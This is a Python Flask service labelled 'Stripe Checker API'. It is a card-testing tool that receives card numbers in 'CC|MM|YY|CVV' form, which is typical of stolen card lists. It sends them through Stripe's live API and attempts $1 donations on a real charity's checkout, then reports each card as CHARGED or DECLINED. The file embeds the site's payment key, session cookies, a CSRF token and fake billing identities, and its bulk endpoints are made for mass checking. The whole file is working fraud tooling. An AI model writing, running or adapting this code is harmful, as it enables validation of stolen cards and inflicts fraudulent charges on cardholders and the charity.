from flask import Flask, request, jsonify
import requests
import random
import time
import os
import re
from datetime import datetime
from urllib.parse import unquote

app = Flask(__name__)

def validate_card_date(month, year):
    """Card expiration validation"""
    try:
        current_year = datetime.now().year
        current_month = datetime.now().month
        
        exp_month = int(month)
        exp_year = int(year) if len(year) == 4 else int("20" + year)
        
        if exp_year < current_year:
            return False, "Card expired"
        elif exp_year == current_year and exp_month < current_month:
            return False, "Card expired"
        elif exp_month < 1 or exp_month > 12:
            return False, "Invalid month"
        elif exp_year > current_year + 20:
            return False, "Invalid year"
            
        return True, "Valid"
    except:
        return False, "Invalid date"

def fetch_cart_token():
    """Fetch cart token from the website"""
    cart_headers = {
        'authority': 'www.onamissionkc.org',
        'accept': 'application/json',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json',
        'origin': 'https://www.onamissionkc.org',
        'referer': 'https://www.onamissionkc.org/donate-now',
        'sec-ch-ua': '"Google Chrome";v="141", "Not?A_Brand";v="8", "Chromium";v="141"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-model': '"Nexus 5"',
        'sec-ch-ua-platform': '"Android"',
        'sec-ch-ua-platform-version': '"6.0"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36'
    }

    cart_data = {
        'amount': {
            'value': 100,
            'currencyCode': 'USD',
        },
        'donationFrequency': 'ONE_TIME',
        'feeAmount': None,
    }

    try:
        response = requests.post(
            'https://www.onamissionkc.org/api/v1/fund-service/websites/62fc11be71fa7a1da8ed62f8/donations/funds/6acfdbc6-2deb-42a5-bdf2-390f9ac5bc7b',
            headers=cart_headers,
            json=cart_data,
            timeout=30
        )
        
        if response.status_code != 200 or 'redirectUrlPath' not in response.json():
            error_msg = response.json().get('error', {}).get('message', 'Failed to create new cart')
            return None, error_msg

        redirect_url = response.json()['redirectUrlPath']
        match = re.search(r'cartToken=([^&]+)', redirect_url)
        if not match:
            return None, 'Unable to extract cart token'
            
        return match.group(1), None
        
    except Exception as e:
        return None, str(e)

def create_payment_method(card_number, exp_month, exp_year, cvc):
    """First API call to create payment method"""
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
    }

    data = f'billing_details[address][city]=Oakford&billing_details[address][country]=US&billing_details[address][line1]=Siles+Avenue&billing_details[address][line2]=&billing_details[address][postal_code]=19053&billing_details[address][state]=PA&billing_details[name]=Geroge+Washintonne&billing_details[email]=grogeh%40gmail.com&type=card&card[number]={card_number}&card[cvc]={cvc}&card[exp_year]={exp_year}&card[exp_month]={exp_month}&allow_redisplay=unspecified&payment_user_agent=stripe.js%2F5445b56991%3B+stripe-js-v3%2F5445b56991%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Fwww.onamissionkc.org&time_on_page=145592&client_attribution_metadata[client_session_id]=22e7d0ec-db3e-4724-98d2-a1985fc4472a&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_config_id]=7904f40e-9588-48b2-bc6b-fb88e0ef71d5&guid=18f2ab46-3a90-48da-9a6e-2db7d67a3b1de3eadd&muid=3c19adce-ab63-41bc-a086-f6840cd1cb6d361f48&sid=9d45db81-2d1e-436a-b832-acc8b6abac4814eb67&key=pk_live_51LwocDFHMGxIu0Ep6mkR59xgelMzyuFAnVQNjVXgygtn8KWHs9afEIcCogfam0Pq6S5ADG2iLaXb1L69MINGdzuO00gFUK9D0e&_stripe_account=acct_1LwocDFHMGxIu0Ep'

    try:
        response = requests.post(
            'https://api.stripe.com/v1/payment_methods',
            headers=headers,
            data=data,
            timeout=30
        )
        
        if response.status_code != 200 or 'id' not in response.json():
            error_msg = response.json().get('error', {}).get('message', 'Unknown error')
            return None, error_msg
            
        return response.json()['id'], None
        
    except Exception as e:
        return None, str(e)

def make_merchant_api_call(cart_token, payment_method_id):
    """Make merchant API call"""
    headers = {
        'authority': 'www.onamissionkc.org',
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
        'content-type': 'application/json',
        'origin': 'https://www.onamissionkc.org',
        'referer': f'https://www.onamissionkc.org/checkout?cartToken={cart_token}',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        'x-csrf-token': 'BZuPjds1rcltODIxYmZiMzc3OGI0YjkyMDM0YzZhM2RlNDI1MWE1'
    }

    cookies = {
        'crumb': 'BZuPjds1rcltODIxYmZiMzc3OGI0YjkyMDM0YzZhM2RlNDI1MWE1',
        'ss_cvr': 'b5544939-8b08-4377-bd39-dfc7822c1376|1760724937850|1760724937850|1760724937850|1',
        'ss_cvt': '1760724937850',
        '__stripe_mid': '3c19adce-ab63-41bc-a086-f6840cd1cb6d361f48',
        '__stripe_sid': '9d45db81-2d1e-436a-b832-acc8b6abac4814eb67'
    }

    json_data = {
        'email': 'grogeh@gmail.com',
        'subscribeToList': False,
        'shippingAddress': {
            'id': '',
            'firstName': '',
            'lastName': '',
            'line1': '',
            'line2': '',
            'city': '',
            'region': 'NY',
            'postalCode': '',
            'country': '',
            'phoneNumber': '',
        },
        'createNewUser': False,
        'newUserPassword': None,
        'saveShippingAddress': False,
        'makeDefaultShippingAddress': False,
        'customFormData': None,
        'shippingAddressId': None,
        'proposedAmountDue': {
            'decimalValue': '1',
            'currencyCode': 'USD',
        },
        'cartToken': cart_token,
        'paymentToken': {
            'stripePaymentTokenType': 'PAYMENT_METHOD_ID',
            'token': payment_method_id,
            'type': 'STRIPE',
        },
        'billToShippingAddress': False,
        'billingAddress': {
            'id': '',
            'firstName': 'Davide',
            'lastName': 'Washintonne',
            'line1': 'Siles Avenue',
            'line2': '',
            'city': 'Oakford',
            'region': 'PA',
            'postalCode': '19053',
            'country': 'US',
            'phoneNumber': '+1361643646',
        },
        'savePaymentInfo': False,
        'makeDefaultPayment': False,
        'paymentCardId': None,
        'universalPaymentElementEnabled': True,
    }

    try:
        response = requests.post(
            'https://www.onamissionkc.org/api/2/commerce/orders',
            headers=headers,
            json=json_data,
            cookies=cookies,
            timeout=30
        )
        
        return response.json(), response.status_code
        
    except Exception as e:
        return {'error': str(e)}, 500

def process_card_check(card_number, exp_month, exp_year, cvc):
    """Process card checking logic"""
    # Format year to 4 digits if needed
    if len(exp_year) == 2:
        exp_year = '20' + exp_year

    # Validate card date
    is_valid_date, date_msg = validate_card_date(exp_month, exp_year)
    if not is_valid_date:
        return {
            'status': 'DECLINED',
            'message': date_msg
        }

    # Create payment method
    payment_method_id, error = create_payment_method(card_number, exp_month, exp_year, cvc)
    if error:
        return {
            'status': 'DECLINED',
            'message': error
        }

    # Attempt merchant API call with retry on errors
    max_retries = 3
    retry_count = 0

    while retry_count < max_retries:
        # Fetch cart token
        cart_token, cart_error = fetch_cart_token()
        if cart_error:
            return {
                'status': 'ERROR',
                'message': f'Unable to create cart: {cart_error}'
            }

        # Make merchant API call
        merchant_result, http_code = make_merchant_api_call(cart_token, payment_method_id)

        if http_code == 200 and 'failureType' not in merchant_result:
            # Success
            return {
                'status': 'CHARGED',
                'message': 'Charged $1 successfully',
                'response': 'CHARGED'
            }

        # Handle specific errors
        if (merchant_result.get('failureType') in 
            ['CART_ALREADY_PURCHASED', 'CART_MISSING', 'STALE_USER_SESSION']):
            retry_count += 1
            continue

        # Other failures
        error_msg = merchant_result.get('failureType', 'Unknown error')
        return {
            'status': 'DECLINED',
            'message': 'Your card was declined',
            'response': error_msg
        }

    # Max retries reached
    return {
        'status': 'ERROR',
        'message': 'Unable to process payment due to persistent errors',
        'response': 'MAX_RETRIES_EXCEEDED'
    }

def parse_pipe_format(card_string):
    """Parse card details from pipe-separated format: CC|MM|YY|CVV"""
    try:
        parts = card_string.split('|')
        if len(parts) == 4:
            return {
                'card_number': parts[0].strip(),
                'exp_month': parts[1].strip(),
                'exp_year': parts[2].strip(),
                'cvc': parts[3].strip()
            }
        return None
    except:
        return None

@app.route('/stripe1', methods=['POST', 'GET'])
def stripe_check():
    """Main endpoint - supports both GET and POST"""
    
    if request.method == 'GET':
        # GET request - check for pipe format first
        card_string = request.args.get('cc', '').strip()
        
        # Try to parse pipe format: CC|MM|YY|CVV
        card_data = parse_pipe_format(card_string)
        if card_data:
            card_number = card_data['card_number']
            exp_month = card_data['exp_month']
            exp_year = card_data['exp_year']
            cvc = card_data['cvc']
        else:
            # Fallback to individual parameters
            card_number = request.args.get('cc', '').strip()
            exp_month = request.args.get('mm', '').strip()
            exp_year = request.args.get('yy', '').strip()
            cvc = request.args.get('cvv', '').strip()
            
    else:
        # POST request - get parameters from JSON body
        card_data = request.json.get('card', {})
        card_number = card_data.get('number', '').strip()
        exp_month = card_data.get('exp_month', '').strip()
        exp_year = card_data.get('exp_year', '').strip()
        cvc = card_data.get('cvc', '').strip()

    # Validate card details
    if not all([card_number, exp_month, exp_year, cvc]):
        return jsonify({
            'status': 'DECLINED', 
            'message': 'Missing card details'
        })

    # Process the card check
    result = process_card_check(card_number, exp_month, exp_year, cvc)
    return jsonify(result)

@app.route('/check', methods=['GET'])
def check_simple():
    """Simple GET endpoint that supports pipe format"""
    card_string = request.args.get('cc', '').strip()
    
    # Parse pipe format: CC|MM|YY|CVV
    card_data = parse_pipe_format(card_string)
    if card_data:
        card_number = card_data['card_number']
        exp_month = card_data['exp_month']
        exp_year = card_data['exp_year']
        cvc = card_data['cvc']
    else:
        # Individual parameters
        card_number = request.args.get('cc', '').strip()
        exp_month = request.args.get('mm', '').strip()
        exp_year = request.args.get('yy', '').strip()
        cvc = request.args.get('cvv', '').strip()

    # Validate card details
    if not all([card_number, exp_month, exp_year, cvc]):
        return jsonify({
            'status': 'DECLINED', 
            'message': 'Missing card details. Use: /check?cc=NUM|MM|YY|CVV or /check?cc=NUM&mm=MM&yy=YY&cvv=CVV'
        })

    # Process the card check
    result = process_card_check(card_number, exp_month, exp_year, cvc)
    return jsonify(result)

@app.route('/pipe', methods=['GET'])
def pipe_only():
    """Endpoint specifically for pipe format"""
    card_string = request.args.get('cc', '').strip()
    
    if not card_string:
        return jsonify({
            'status': 'ERROR',
            'message': 'Missing card data. Use: /pipe?cc=CC|MM|YY|CVV'
        })
    
    # Parse pipe format
    card_data = parse_pipe_format(card_string)
    if not card_data:
        return jsonify({
            'status': 'ERROR',
            'message': 'Invalid format. Use: CC|MM|YY|CVV'
        })
    
    # Process the card check
    result = process_card_check(
        card_data['card_number'],
        card_data['exp_month'], 
        card_data['exp_year'],
        card_data['cvc']
    )
    return jsonify(result)

@app.route('/health', methods=['GET'])
def health_check():
    """Health check endpoint for Render"""
    return jsonify({'status': 'OK', 'message': 'Service is running'})

@app.route('/', methods=['GET'])
def home():
    """Home endpoint with usage instructions"""
    instructions = {
        'message': 'Stripe Checker API is running',
        'usage': {
            'GET_Pipe_Format': '/check?cc=5317146729293447|07|28|947',
            'GET_Individual_Params': '/check?cc=5317146729293447&mm=07&yy=28&cvv=947',
            'GET_Pipe_Only': '/pipe?cc=5317146729293447|07|28|947',
            'POST_JSON': 'POST /stripe1 with JSON body'
        },
        'examples': {
            'pipe_format': 'CC|MM|YY|CVV',
            'test_card': '5317146729293447|07|28|947'
        }
    }
    return jsonify(instructions)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
